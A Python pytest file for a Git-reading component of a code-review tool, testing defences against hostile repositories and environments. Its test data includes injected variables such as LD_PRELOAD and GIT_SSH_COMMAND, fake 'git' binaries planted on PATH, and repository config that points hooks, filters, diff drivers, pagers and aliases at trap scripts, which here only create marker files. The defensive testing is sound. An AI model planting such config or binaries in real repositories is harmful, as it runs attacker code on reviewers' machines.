from __future__ import annotations

import hashlib
import json
import os
import shutil
import struct
import sys
import tempfile
import zlib
from collections.abc import Callable
from pathlib import Path

import pytest
from gitrepo import GitRepo

from codeveto import git as gitmod
from codeveto.git import (
    CONFIG_OVERRIDES,
    EMPTY_TREE,
    FLAG_INVALID_PATH,
    FLAG_MODE_CHANGE,
    FLAG_NON_UTF8,
    FLAG_NUL_BYTES,
    Anchor,
    Git,
    GitError,
    Limits,
    read_commit,
    read_range,
    read_staged,
)
from codeveto.model import Changeset, FileChange, FileKind, FileStatus, Hunk

# --- helpers -----------------------------------------------------------------

# Shell-script traps, the logging ``git`` wrapper, symlinks, FIFOs and exec bits
# need a POSIX system.
posix_only = pytest.mark.skipif(os.name == "nt", reason="needs POSIX scripts and file modes")


def files(changeset: Changeset) -> dict[str, FileChange]:
    return {f.path: f for f in changeset.files}


def only(changeset: Changeset) -> FileChange:
    assert len(changeset.files) == 1, changeset.files
    return changeset.files[0]


def numbered(n: int, prefix: str = "line") -> str:
    return "".join(f"{prefix}-{i:03d}-aaaaaaaaaaaaaaaa\n" for i in range(n))


@pytest.fixture
def git_log(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """Put a logging ``git`` wrapper first on PATH; return its JSON-lines log."""
    real = shutil.which("git")
    assert real
    bindir = tmp_path / "wrapbin"
    bindir.mkdir()
    log = tmp_path / "git-log.jsonl"
    wrapper = bindir / "git"
    wrapper.write_text(
        f"#!{sys.executable} -I\n"
        "import json, os, sys, time\n"
        "args = sys.argv[1:]\n"
        f"with open({str(log)!r}, 'a') as f:\n"
        "    f.write(json.dumps({'argv': args, 'env': dict(os.environ)}) + '\\n')\n"
        "if 'codeveto-test-sleep' in args:\n"
        "    time.sleep(30)\n"
        "    sys.exit(0)\n"
        f"os.execv({real!r}, [{real!r}, *args])\n",
        encoding="utf-8",
    )
    wrapper.chmod(0o755)
    monkeypatch.setenv("PATH", f"{bindir}{os.pathsep}{os.environ.get('PATH', '')}")
    return log


def calls(log: Path) -> list[dict[str, object]]:
    return [json.loads(line) for line in log.read_text(encoding="utf-8").splitlines()]


def two_commits(repo: GitRepo) -> tuple[str, str]:
    base = repo.commit_files({"a.py": "one\ntwo\nthree\n", "b.txt": "keep\n"}, "base")
    head = repo.commit_files({"a.py": "one\nTWO\nthree\nfour\n"}, "head")
    return base, head


# --- legacy checklist ----------------------------------------------------------
#
# Every environment variable, -c option, cap and check of legacy _Git.__init__,
# run, resolve, isolate, _safe_name, _copy_index and _split_index_name, with the
# test that exercises it in the new code path.

LEGACY_ENV = {
    "GIT_CONFIG_NOSYSTEM": "1",
    "GIT_CONFIG_GLOBAL": os.devnull,
    "GIT_ATTR_NOSYSTEM": "1",
    "GIT_NO_REPLACE_OBJECTS": "1",
    "GIT_NO_LAZY_FETCH": "1",
    "GIT_ALLOW_PROTOCOL": "",
    "GIT_TERMINAL_PROMPT": "0",
    "GIT_OPTIONAL_LOCKS": "0",
    "LC_ALL": "C",
}
PRIVATE_DIR_ENV = ("HOME", "USERPROFILE", "TMPDIR", "TEMP", "TMP")
PASSTHROUGH_ENV = ("SYSTEMROOT", "WINDIR", "COMSPEC")
LEGACY_CONFIG = (
    "core.fsmonitor=false",
    f"core.hooksPath={os.devnull}",
    # SPEC 5.1 additions
    "core.untrackedCache=false",
    f"core.excludesFile={os.devnull}",
    f"core.attributesFile={os.devnull}",
    "core.commitGraph=false",
    "core.multiPackIndex=false",
)
# Inherited variables that must never reach Git.
HOSTILE_ENV = {
    "GIT_DIR": "/nonexistent",
    "GIT_WORK_TREE": "/nonexistent",
    "GIT_INDEX_FILE": "/nonexistent",
    "GIT_OBJECT_DIRECTORY": "/nonexistent",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES": "/nonexistent",
    "GIT_EXTERNAL_DIFF": "/nonexistent",
    "GIT_PAGER": "/nonexistent",
    "PAGER": "/nonexistent",
    "GIT_CONFIG_COUNT": "1",
    "GIT_CONFIG_KEY_0": "core.hooksPath",
    "GIT_CONFIG_VALUE_0": "/nonexistent",
    "GIT_CONFIG_PARAMETERS": "'core.hookspath'='/nonexistent'",
    "GIT_SSH_COMMAND": "/nonexistent",
    "GIT_ASKPASS": "/nonexistent",
    "GIT_TRACE": "1",
    "LD_PRELOAD": "/nonexistent.so",
    "DYLD_INSERT_LIBRARIES": "/nonexistent.dylib",
    "BASH_ENV": "/nonexistent",
    "XDG_CONFIG_HOME": "/nonexistent",
}

CHECKLIST = {
    # _Git.__init__
    "git resolved from PATH outside the repository": "test_planted_git_in_repository_never_runs",
    "relative PATH entries are dropped": "test_relative_path_entry_never_runs",
    "case-variant and firmlink PATH entries": "test_path_identity_variants_never_run",
    "enclosing repositories are excluded": "test_planted_git_in_parent_repository_never_runs",
    "the resolved executable is checked": "test_git_symlinked_into_repository_never_runs",
    "no git outside the repository is an error": "test_planted_git_in_repository_never_runs",
    "scrubbed environment, each variable": "test_environment_and_argv_on_every_call",
    "private HOME/USERPROFILE/TMPDIR/TEMP/TMP": "test_environment_and_argv_on_every_call",
    "total Git time budget": "test_total_time_budget",
    # run
    "--no-pager and every -c option": "test_environment_and_argv_on_every_call",
    "--git-dir for reads, -C only for ref lookups": "test_environment_and_argv_on_every_call",
    "safe.directory only for target commands": "test_safe_directory_only_for_target",
    "commit-graph ignored": "test_forged_commit_graph_merge_base",
    "multi-pack index ignored": "test_forged_multi_pack_index",
    "core.attributesFile from repository config ignored": "test_repository_attributes_file_ignored",
    "stderr never surfaces": "test_failures_are_sanitized",
    "per-invocation output cap": "test_output_cap",
    "per-invocation timeout": "test_call_timeout",
    "non-zero exit is an error": "test_failures_are_sanitized",
    # resolve
    "reject options, .., refspecs, controls, long refs": "test_resolve_rejects",
    "--end-of-options before every revision": "test_end_of_options_for_option_named_ref",
    "hex is an object, names are refs, no shadowing": "test_ambiguous_and_shadowed_refs",
    "suffixes walk verified parents (no grafts/shallow)": "test_grafts_and_shallow_ignored",
    "must resolve to a commit": "test_resolve_requires_a_commit",
    "full object ID returned": "test_resolve_accepts_revisions",
    # isolate
    "private bare repository, empty template": "test_isolate",
    "object store borrowed as an alternate": "test_isolate",
    "object format follows the target": "test_isolate_sha256",
    "target config/attributes/hooks/filters ignored": "test_hostile_repository_has_no_effect",
    "replace refs ignored": "test_replace_refs_ignored",
    # _safe_name
    "invalid paths become placeholders": "test_safe_name",
    "placeholders reach the changeset with an issue": "test_hostile_paths_become_placeholders",
    # _copy_index
    "index must be a regular file (no symlink)": "test_copy_index_rejects_symlink",
    "O_NOFOLLOW when opening the index": "test_copy_index_does_not_follow_swapped_symlink",
    "symlinked index refused in staged mode": "test_staged_symlinked_index_refused",
    "index size cap": "test_copy_index_size_cap",
    "index replaced while opening": "test_copy_index_detects_swap",
    "index grew while reading": "test_copy_index_detects_growth",
    "index rewritten while reading (mtime)": "test_copy_index_detects_rewrite",
    "never overwrite the destination": "test_copy_index_never_overwrites",
    # _split_index_name
    "index header validated": "test_split_index_rejects_malformed",
    "entries, v4 prefixes, padding and extensions bounded": "test_split_index_rejects_malformed",
    "link extension located": "test_split_index_name_parses",
    "staged mode copies the shared index": "test_staged_split_index",
    # object verification (SPEC 5.1)
    "forged blob skipped": "test_forged_loose_blob_is_skipped",
    "forged tree or commit fails the read": "test_forged_tree_or_commit_fails",
}


def test_checklist_is_covered() -> None:
    for item, name in CHECKLIST.items():
        assert callable(globals().get(name)), f"{item}: missing {name}"


@posix_only
def test_environment_and_argv_on_every_call(
    git_repo: GitRepo, git_log: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    base, head = two_commits(git_repo)
    git_repo.write("b.txt", "staged\n")
    git_repo.stage()
    for name, value in HOSTILE_ENV.items():
        monkeypatch.setenv(name, value)
    git_log.write_text("", encoding="utf-8")  # drop the fixture builder's own calls
    read_range(git_repo.path, base, head)
    read_commit(git_repo.path, head)
    read_staged(git_repo.path, anchor=Anchor(head, "head"))
    records = calls(git_log)
    assert records
    real_home = Path.home().resolve()
    subcommands = set()
    for record in records:
        argv, env = record["argv"], record["env"]
        assert isinstance(argv, list)
        assert isinstance(env, dict)
        for name, value in LEGACY_ENV.items():
            assert env.get(name) == value, name
        private = {Path(env[name]) for name in PRIVATE_DIR_ENV}
        for value in private:
            assert value.resolve().is_relative_to(tempfile_root()), value
            assert "codeveto-git-" in str(value)
            assert not value.resolve().is_relative_to(real_home)
        assert env["HOME"] == env["USERPROFILE"]
        assert env["TMPDIR"] == env["TEMP"] == env["TMP"]
        allowed = {*LEGACY_ENV, *PRIVATE_DIR_ENV, *PASSTHROUGH_ENV, "PATH", "XDG_CONFIG_HOME"}
        assert set(env) - {"__CF_USER_TEXT_ENCODING"} <= allowed
        assert env["XDG_CONFIG_HOME"] == env["HOME"]
        for name in HOSTILE_ENV:
            if name != "XDG_CONFIG_HOME":
                assert name not in env, name
        repo_dir = str(git_repo.path.resolve())
        assert all(not entry.startswith(repo_dir) for entry in env["PATH"].split(os.pathsep))
        assert argv[0] == "--no-pager"
        configs = [argv[i + 1] for i, arg in enumerate(argv) if arg == "-c"]
        for option in (*LEGACY_CONFIG, *CONFIG_OVERRIDES):
            assert option in configs, option
        rest = argv[1 + 2 * len(configs) :]
        if rest[0] == "init":
            assert "--template=" in rest
            assert "--bare" in rest
            subcommands.add("init")
            continue
        source = str(git_repo.path.resolve())
        if rest[0] == "-C":
            assert rest[2] in ("rev-parse", "symbolic-ref"), rest
            assert Path(rest[1]) == git_repo.path.resolve()
            assert f"safe.directory={source}" in configs
        else:
            assert not any(c.startswith("safe.directory") for c in configs)
            assert rest[0].startswith("--git-dir=")
            assert rest[0].endswith("review.git")
        command = rest[2] if rest[0] == "-C" else rest[1]
        subcommands.add(command)
        if command == "diff-tree":
            for option in ("-M50%", "-t", "--no-ext-diff", "--no-textconv", "--raw", "-z", "-r"):
                assert option in rest, option
        if command == "diff":
            for option in ("--no-ext-diff", "--no-textconv", "--text", "--unified=0"):
                assert option in rest, option
    assert {"init", "rev-parse", "diff-tree", "write-tree", "diff", "cat-file"} <= subcommands


def tempfile_root() -> Path:
    return Path(tempfile.gettempdir()).resolve()


def plant_git(directory: Path, marker: Path) -> Path:
    """A ``git`` that records it ran and then fails."""
    directory.mkdir(parents=True, exist_ok=True)
    planted = directory / "git"
    planted.write_text(f"#!/bin/sh\n: > '{marker}'\nexit 1\n", encoding="utf-8")
    planted.chmod(0o755)
    return planted


def real_git_dir() -> str:
    real = shutil.which("git")
    assert real
    return str(Path(real).parent)


@posix_only
def test_planted_git_in_repository_never_runs(
    git_repo: GitRepo, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _, head = two_commits(git_repo)
    marker = tmp_path / "planted-git-ran"
    planted = plant_git(git_repo.path / ".venv" / "bin", marker)
    monkeypatch.setenv("PATH", os.pathsep.join([str(planted.parent), real_git_dir()]))
    assert only(read_commit(git_repo.path, head)).path == "a.py"
    assert not marker.exists()
    # With only the planted Git on PATH there is nothing safe to run.
    monkeypatch.setenv("PATH", str(planted.parent))
    with pytest.raises(GitError) as raised:
        read_commit(git_repo.path, head)
    assert raised.value.reason == "no-git"
    assert not marker.exists()


@posix_only
def test_relative_path_entry_never_runs(
    git_repo: GitRepo, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _, head = two_commits(git_repo)
    marker = tmp_path / "planted-git-ran"
    elsewhere = tmp_path / "elsewhere"
    plant_git(elsewhere / "tools", marker)
    # Relative to the working directory (not the repository): only the
    # relative-entry rule keeps this one out.
    monkeypatch.chdir(elsewhere)
    monkeypatch.setenv("PATH", os.pathsep.join(["tools", real_git_dir()]))
    assert only(read_commit(git_repo.path, head)).path == "a.py"
    assert not marker.exists()


@posix_only
def test_path_identity_variants_never_run(
    make_git_repo: Callable[..., GitRepo], tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = make_git_repo("CaseRepo")
    head = repo.commit_files({"a.py": "x\n"}, "A")
    marker = tmp_path / "planted-git-ran"
    planted = plant_git(repo.path / ".venv" / "bin", marker)
    variants = []
    upper = Path(str(planted.parent).replace("/CaseRepo/", "/CASEREPO/"))
    if upper.is_dir():  # case-insensitive file system
        variants.append(upper)
    firmlink = Path("/System/Volumes/Data" + str(planted.parent.resolve()))
    if firmlink.is_dir():  # macOS data-volume firmlink
        variants.append(firmlink)
    if not variants:
        pytest.skip("no case-insensitive or firmlinked path to the repository here")
    real = real_git_dir()
    for entry in variants:
        monkeypatch.setenv("PATH", os.pathsep.join([str(entry), real]))
        assert only(read_commit(repo.path, head)).path == "a.py"
        assert not marker.exists(), entry


@posix_only
def test_planted_git_in_parent_repository_never_runs(
    git_repo: GitRepo, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    git_repo.commit_files({"sub/a.py": "1\n"}, "base")
    head = git_repo.commit_files({"sub/a.py": "2\n"}, "head")
    marker = tmp_path / "planted-git-ran"
    planted = plant_git(git_repo.path / "tools", marker)
    monkeypatch.setenv("PATH", os.pathsep.join([str(planted.parent), real_git_dir()]))
    # Reviewing from a subdirectory: tools/ is outside it but inside the repository.
    assert only(read_commit(git_repo.path / "sub", head)).path == "sub/a.py"
    assert not marker.exists()


@posix_only
def test_git_symlinked_into_repository_never_runs(
    git_repo: GitRepo, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _, head = two_commits(git_repo)
    marker = tmp_path / "planted-git-ran"
    planted = plant_git(git_repo.path / "tools", marker)
    outside = tmp_path / "outside-bin"
    outside.mkdir()
    (outside / "git").symlink_to(planted)
    monkeypatch.setenv("PATH", os.pathsep.join([str(outside), real_git_dir()]))
    assert only(read_commit(git_repo.path, head)).path == "a.py"
    assert not marker.exists()


def test_safe_directory_only_for_target(git_repo: GitRepo, tmp_path: Path) -> None:
    git = make_git(git_repo, tmp_path)
    source = git_repo.path.resolve()
    target = git.argv(["rev-parse", "HEAD"], source=True)
    assert f"safe.directory={source}" in target
    assert target[target.index(f"safe.directory={source}") - 1] == "-c"
    for args in (["cat-file", "--batch"], ["init", "-q", "x"]):
        assert not any("safe.directory" in arg for arg in git.argv(args))


def make_git(repo: GitRepo, tmp_path: Path, **kwargs: float) -> Git:
    temp = tmp_path / "gitstate"
    temp.mkdir(exist_ok=True)
    return Git(repo.path.resolve(), temp, **kwargs)


def test_failures_are_sanitized(git_repo: GitRepo, tmp_path: Path) -> None:
    two_commits(git_repo)
    git = make_git(git_repo, tmp_path)
    git.isolate()
    with pytest.raises(GitError) as raised:
        git.run(["cat-file", "-p", "\x1b[31mnot-an-object"])
    message = str(raised.value)
    assert raised.value.reason == "failed"
    assert "\x1b" not in message
    assert "fatal" not in message
    assert message.startswith("Git cat-file failed")


def test_output_cap(git_repo: GitRepo, tmp_path: Path) -> None:
    base, _ = two_commits(git_repo)
    git = make_git(git_repo, tmp_path)
    git.isolate()
    assert git.run(["cat-file", "-p", f"{base}:a.py"]) == b"one\ntwo\nthree\n"
    with pytest.raises(GitError) as raised:
        git.run(["cat-file", "-p", f"{base}:a.py"], cap=5)
    assert raised.value.reason == "output-cap"


@posix_only
def test_call_timeout(git_repo: GitRepo, tmp_path: Path, git_log: Path) -> None:
    git = make_git(git_repo, tmp_path, call_timeout=0.3)
    with pytest.raises(GitError) as raised:
        git.run(["codeveto-test-sleep"])
    assert raised.value.reason == "timeout"


@posix_only
def test_total_time_budget(git_repo: GitRepo, tmp_path: Path, git_log: Path) -> None:
    _, head = two_commits(git_repo)
    git = make_git(git_repo, tmp_path, time_budget=0.3)
    with pytest.raises(GitError) as raised:
        git.run(["codeveto-test-sleep"])
    assert raised.value.reason == "time-budget"
    with pytest.raises(GitError) as raised:
        git.run(["rev-parse", "HEAD"], source=True)
    assert raised.value.reason == "time-budget"
    # A budget spent before the file list is read fails the read.
    with pytest.raises(GitError) as raised:
        read_commit(git_repo.path, head, limits=Limits(git_seconds=1e-9))
    assert raised.value.reason == "time-budget"


@pytest.mark.parametrize(
    "ref",
    [
        "",
        "-x",
        "--output=/tmp/x",
        "+refs/heads/a:refs/heads/b",
        "refs/heads/a:refs/heads/b",
        "main..feature",
        "main...feature",
        "HEAD:a.py",
        "HEAD@{1}",
        "HEAD^{tree}",
        "^main",
        "HEAD^-",
        "main^!",
        "~1",
        "a\nb",
        "a\tb",
        "a b",
        "a\x7fb",
        "a\x1b[31m",
        "ma*n",
        "ma?n",
        "ma[n]",
        "a\\b",
        "x" * 1025,
    ],
)
def test_resolve_rejects(git_repo: GitRepo, tmp_path: Path, ref: str) -> None:
    two_commits(git_repo)
    git = make_git(git_repo, tmp_path)
    git.isolate()
    with pytest.raises(GitError) as raised:
        git.resolve(ref)
    assert raised.value.reason == "invalid-ref"


def test_resolve_requires_a_commit(git_repo: GitRepo, tmp_path: Path) -> None:
    base, _ = two_commits(git_repo)
    tree = git_repo.git("rev-parse", f"{base}^{{tree}}")
    blob = git_repo.git("rev-parse", f"{base}:a.py")
    git = make_git(git_repo, tmp_path)
    git.isolate()
    for ref in (tree, blob, "no-such-branch", "0" * 40):
        with pytest.raises(GitError) as raised:
            git.resolve(ref)
        assert raised.value.reason == "unknown-ref"
    with pytest.raises(GitError):
        git.resolve(None)  # type: ignore[arg-type]


def test_resolve_accepts_revisions(git_repo: GitRepo, tmp_path: Path) -> None:
    base, head = two_commits(git_repo)
    git_repo.git("tag", "v1", base)
    git = make_git(git_repo, tmp_path)
    git.isolate()
    assert git.resolve("HEAD") == head
    assert git.resolve("main") == head
    assert git.resolve("HEAD~1") == base
    assert git.resolve("HEAD^") == base
    assert git.resolve("v1") == base
    assert git.resolve(head[:10]) == head


def test_isolate(git_repo: GitRepo, tmp_path: Path) -> None:
    base, _ = two_commits(git_repo)
    git_repo.git("config", "core.bigFileThreshold", "1k")
    git = make_git(git_repo, tmp_path)
    assert git.isolate() == "sha1"
    alternates = (git.bare / "objects" / "info" / "alternates").read_bytes()
    assert Path(os.fsdecode(alternates.rstrip(b"\n"))) == (git_repo.git_dir / "objects").resolve()
    assert not (git.bare / "hooks").exists()
    assert not (git.bare / "info").exists()
    assert "bigFileThreshold" not in (git.bare / "config").read_text(encoding="utf-8")
    assert not list((git.bare / "refs").rglob("*")) or all(
        p.is_dir() for p in (git.bare / "refs").rglob("*")
    )
    # Reads go through the isolation repository and still see the objects.
    assert git.run(["cat-file", "-p", f"{base}:b.txt"]) == b"keep\n"


def test_isolate_sha256(make_git_repo: Callable[..., GitRepo], tmp_path: Path) -> None:
    repo = make_git_repo("sha256", object_format="sha256")
    base, head = two_commits(repo)
    assert len(head) == 64
    changeset = read_commit(repo.path, head)
    assert changeset.base == base
    assert only(changeset).added_lines == frozenset({2, 4})
    root = read_commit(repo.path, base)
    assert root.anchor == EMPTY_TREE["sha256"]


@pytest.mark.parametrize(
    ("raw", "ok"),
    [
        (b"src/ok.py", True),
        ("caf\u00e9/na\u00efve.txt".encode(), True),
        (b"\xff.py", False),
        ("a\u202eb.py".encode(), False),
        ("a\u2066b.py".encode(), False),
        ("a\u200bb.py".encode(), False),
        (b"a\nb.py", False),
        (b"a\x1b[31mb", False),
        (b"a\x7fb", False),
        ("a\u2028b".encode(), False),
        ("a\u2029b".encode(), False),
        (b"", False),
        (b"./a", False),
        (b"a/./b", False),
        (b"a/../b", False),
        (b"..", False),
        (b"a//b", False),
        (b"a/", False),
        (b"a\\b", False),
    ],
)
def test_safe_name(raw: bytes, ok: bool) -> None:
    name, valid = gitmod._safe_name(raw)
    assert valid is ok
    if ok:
        assert name == raw.decode()
    else:
        assert name.startswith("/[unsupported path ")
        assert name == gitmod._safe_name(raw)[0]
        assert name.isprintable()
        # A placeholder is itself an invalid path, so no real file can equal it.
        assert gitmod._safe_name(name.encode())[1] is False


# --- index copy and split index ------------------------------------------------


@posix_only
def test_copy_index_rejects_symlink(tmp_path: Path) -> None:
    real = tmp_path / "real-index"
    real.write_bytes(b"DIRC")
    link = tmp_path / "index"
    link.symlink_to(real)
    with pytest.raises(GitError) as raised:
        gitmod._copy_index(link, tmp_path / "copy")
    assert raised.value.reason == "bad-index"
    fifo = tmp_path / "fifo"
    os.mkfifo(fifo)
    with pytest.raises(GitError):
        gitmod._copy_index(fifo, tmp_path / "copy2")


def test_copy_index_size_cap(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    index = tmp_path / "index"
    index.write_bytes(b"x" * 100)
    monkeypatch.setattr(gitmod, "MAX_INDEX_BYTES", 99)
    with pytest.raises(GitError) as raised:
        gitmod._copy_index(index, tmp_path / "copy")
    assert "limit" in str(raised.value)
    monkeypatch.setattr(gitmod, "MAX_INDEX_BYTES", 100)
    gitmod._copy_index(index, tmp_path / "copy2")
    assert (tmp_path / "copy2").read_bytes() == b"x" * 100


def test_copy_index_detects_swap(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    index = tmp_path / "index"
    index.write_bytes(b"x" * 10)
    other = tmp_path / "other"
    other.write_bytes(b"y" * 10)
    real_fstat = os.fstat
    monkeypatch.setattr(gitmod.os, "fstat", lambda fd: os.stat(other))
    with pytest.raises(GitError) as raised:
        gitmod._copy_index(index, tmp_path / "copy")
    assert "opened" in str(raised.value)
    monkeypatch.setattr(gitmod.os, "fstat", real_fstat)


class _RacingReader:
    """Wraps the index stream; ``race`` runs once, right after the first read."""

    def __init__(self, stream: object, race: Callable[[], None]) -> None:
        self._stream = stream
        self._race: Callable[[], None] | None = race

    def read(self, size: int = -1) -> bytes:
        block = self._stream.read(size)  # type: ignore[attr-defined]
        if self._race is not None:
            race, self._race = self._race, None
            race()
        return block

    def __getattr__(self, name: str) -> object:
        return getattr(self._stream, name)

    def __enter__(self) -> _RacingReader:
        return self

    def __exit__(self, *exc: object) -> None:
        self._stream.close()  # type: ignore[attr-defined]


def race_index(monkeypatch: pytest.MonkeyPatch, race: Callable[[], None]) -> None:
    real_fdopen = os.fdopen
    monkeypatch.setattr(
        gitmod.os, "fdopen", lambda fd, *a, **k: _RacingReader(real_fdopen(fd, *a, **k), race)
    )


def test_copy_index_detects_growth(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    index = tmp_path / "index"
    index.write_bytes(b"x" * 10)
    before = index.stat().st_mtime_ns

    def append() -> None:  # a concurrent `git add` extends the file mid-copy
        with index.open("ab") as stream:
            stream.write(b"more entries")
        os.utime(index, ns=(before, before))  # only the growth gives it away

    race_index(monkeypatch, append)
    with pytest.raises(GitError) as raised:
        gitmod._copy_index(index, tmp_path / "copy")
    assert "changed while it was being read" in str(raised.value)


def test_copy_index_detects_rewrite(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    index = tmp_path / "index"
    index.write_bytes(b"x" * 10)
    before = index.stat().st_mtime_ns

    def rewrite() -> None:  # same size, new content and mtime
        with index.open("r+b") as stream:
            stream.write(b"y" * 10)
        os.utime(index, ns=(before + 5_000_000_000, before + 5_000_000_000))

    race_index(monkeypatch, rewrite)
    with pytest.raises(GitError) as raised:
        gitmod._copy_index(index, tmp_path / "copy")
    assert "changed while it was being read" in str(raised.value)
    # Without a race the same file copies cleanly.
    monkeypatch.undo()
    gitmod._copy_index(index, tmp_path / "copy2")


@posix_only
def test_copy_index_does_not_follow_swapped_symlink(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """After the lstat check the index becomes a symlink to the very same file:
    only O_NOFOLLOW stops the open (the identity check alone would pass)."""
    index = tmp_path / "index"
    index.write_bytes(b"DIRC")
    moved = tmp_path / "moved-index"
    real_lstat = Path.lstat

    def lstat_then_swap(self: Path) -> os.stat_result:
        result = real_lstat(self)
        if self == index:
            index.rename(moved)
            index.symlink_to(moved)
        return result

    monkeypatch.setattr(Path, "lstat", lstat_then_swap)
    with pytest.raises(OSError):
        gitmod._copy_index(index, tmp_path / "copy")
    assert not (tmp_path / "copy").exists()


def test_copy_index_never_overwrites(tmp_path: Path) -> None:
    index = tmp_path / "index"
    index.write_bytes(b"x")
    dest = tmp_path / "copy"
    dest.write_bytes(b"keep")
    with pytest.raises(FileExistsError):
        gitmod._copy_index(index, dest)
    assert dest.read_bytes() == b"keep"


def index_entry(path: bytes, *, version: int = 2, extended: bool = False) -> bytes:
    flags = len(path) | (0x4000 if extended else 0)
    body = b"\0" * 40 + b"\x11" * 20 + struct.pack(">H", flags)
    if extended:
        body += b"\0\0"
    if version == 4:
        return body + b"\x00" + path + b"\0"
    body += path + b"\0"
    return body + b"\0" * (-len(body) % 8)


def index_bytes(
    entries: list[bytes], *, version: int = 2, extensions: bytes = b"", count: int | None = None
) -> bytes:
    header = struct.pack(">4sII", b"DIRC", version, len(entries) if count is None else count)
    return header + b"".join(entries) + extensions + b"\x22" * 20


def write_index(tmp_path: Path, data: bytes) -> Path:
    path = tmp_path / "index-under-test"
    path.write_bytes(data)
    return path


def test_split_index_name_parses(tmp_path: Path) -> None:
    link = b"\xab" * 20
    for version in (2, 3, 4):
        entries = [index_entry(b"a.py", version=version), index_entry(b"dir/b", version=version)]
        if version == 3:
            entries.append(index_entry(b"c", version=3, extended=True))
        ext = b"TREE" + struct.pack(">I", 3) + b"xyz" + b"link" + struct.pack(">I", 20) + link
        path = write_index(tmp_path, index_bytes(entries, version=version, extensions=ext))
        assert gitmod._split_index_name(path, 20) == "sharedindex." + "ab" * 20
        path = write_index(tmp_path, index_bytes(entries, version=version))
        assert gitmod._split_index_name(path, 20) is None
    # An all-zero link means "not split".
    ext = b"link" + struct.pack(">I", 20) + b"\0" * 20
    path = write_index(tmp_path, index_bytes([index_entry(b"a")], extensions=ext))
    assert gitmod._split_index_name(path, 20) is None


@pytest.mark.parametrize(
    ("data", "message"),
    [
        (b"DIRC", "header"),
        (b"XXXX" + struct.pack(">II", 2, 0) + b"\0" * 20, "header"),
        (b"DIRC" + struct.pack(">II", 5, 0) + b"\0" * 20, "header"),
        (index_bytes([], count=1), "entry"),
        (index_bytes([index_entry(b"a", version=3, extended=True)]), "v2"),
        (
            index_bytes([b"\0" * 40 + b"\x11" * 20 + struct.pack(">H", 8) + b"abcdefgh"]),
            "unterminated Git index path",
        ),
        (
            index_bytes([b"\0" * 62 + b"\x80" * 12 + b"a\0"], version=4),
            "prefix",
        ),
        (index_bytes([index_entry(b"a")], extensions=b"lin"), "extension header"),
        (
            index_bytes([index_entry(b"a")], extensions=b"TREE" + struct.pack(">I", 99)),
            "extension",
        ),
        (
            index_bytes(
                [index_entry(b"a")],
                extensions=(b"link" + struct.pack(">I", 20) + b"\x01" * 20) * 2,
            ),
            "link",
        ),
        (
            index_bytes([index_entry(b"a")], extensions=b"link" + struct.pack(">I", 4) + b"abcd"),
            "link",
        ),
    ],
)
def test_split_index_rejects_malformed(tmp_path: Path, data: bytes, message: str) -> None:
    path = write_index(tmp_path, data)
    with pytest.raises(GitError) as raised:
        gitmod._split_index_name(path, 20)
    assert message in str(raised.value)
    assert raised.value.reason == "bad-index"


# --- hostile repositories --------------------------------------------------------


def arm_traps(repo: GitRepo, tmp_path: Path, *, filter_process: bool = False) -> Path:
    """Configure repository-controlled program hooks; return the marker dir.

    ``filter.<driver>.process`` makes every later Git command in the repository
    fail once its trap exits, so it is armed on its own.
    """
    markers = tmp_path / "markers"
    markers.mkdir()
    scripts = tmp_path / "traps"
    scripts.mkdir()

    def trap(name: str) -> str:
        script = scripts / f"{name}.sh"
        script.write_text(f"#!/bin/sh\n: > '{markers / name}'\nexit 0\n", encoding="utf-8")
        script.chmod(0o755)
        return str(script)

    hooks = tmp_path / "hooks"
    hooks.mkdir()
    for hook in ("pre-commit", "post-checkout", "post-index-change", "reference-transaction"):
        target = hooks / hook
        shutil.copy(trap(f"hook-{hook}"), target)
        target.chmod(0o755)
    config = f"""
[diff]
\texternal = {trap("diff-external")}
[diff "evil"]
\ttextconv = {trap("textconv")}
\tcommand = {trap("diff-command")}
[filter "evil"]
\tclean = {trap("filter-clean")}
\tsmudge = {trap("filter-smudge")}
[core]
\thooksPath = {hooks}
\tfsmonitor = {trap("fsmonitor")}
\tpager = {trap("pager")}
\tsshCommand = {trap("ssh")}
[alias]
\tevil = !{trap("alias")}
\trev-parse = !{trap("alias-rev-parse")}
\tdiff-tree = !{trap("alias-diff-tree")}
\tcat-file = !{trap("alias-cat-file")}
[pager]
\tdiff = {trap("pager-diff")}
"""
    if filter_process:
        config = f"""
[filter "evil"]
\tprocess = {trap("filter-process")}
\trequired = true
"""
    with (repo.git_dir / "config").open("a", encoding="utf-8") as stream:
        stream.write(config)
    return markers


@posix_only
@pytest.mark.parametrize("filter_process", [False, True], ids=["drivers", "filter-process"])
def test_hostile_repository_has_no_effect(
    git_repo: GitRepo, tmp_path: Path, filter_process: bool
) -> None:
    # plain.txt has no diff driver, so diff.external is what would run for it.
    attributes = "* diff=evil filter=evil\nplain.txt !diff\n"
    files_ = {".gitattributes": attributes, "a.py": "one\ntwo\n", "plain.txt": "p\n"}
    base = git_repo.commit_files(files_, "base")
    head = git_repo.commit_files({"a.py": "one\nTWO\n", "plain.txt": "P\n"}, "head")
    git_repo.write("a.py", "one\nTWO\nthree\n")
    git_repo.stage("a.py")
    markers = arm_traps(git_repo, tmp_path, filter_process=filter_process)

    changesets = [
        read_range(git_repo.path, base, head),
        read_range(git_repo.path, base, head, comparison="direct"),
        read_commit(git_repo.path, head),
        read_staged(git_repo.path, anchor=Anchor(head, "head")),
    ]
    assert sorted(p.name for p in markers.iterdir()) == []
    for changeset in changesets:
        change = files(changeset)["a.py"]
        assert change.new_text is not None
        assert change.new_text.startswith("one\nTWO\n")
        assert change.hunks
    assert files(changesets[3])["a.py"].added_lines == frozenset({3})

    # The traps are live: ordinary Git commands in this repository fire them.
    if filter_process:
        git_repo.run("hash-object", "a.py", check=False)
        assert {p.name for p in markers.iterdir()} == {"filter-process"}
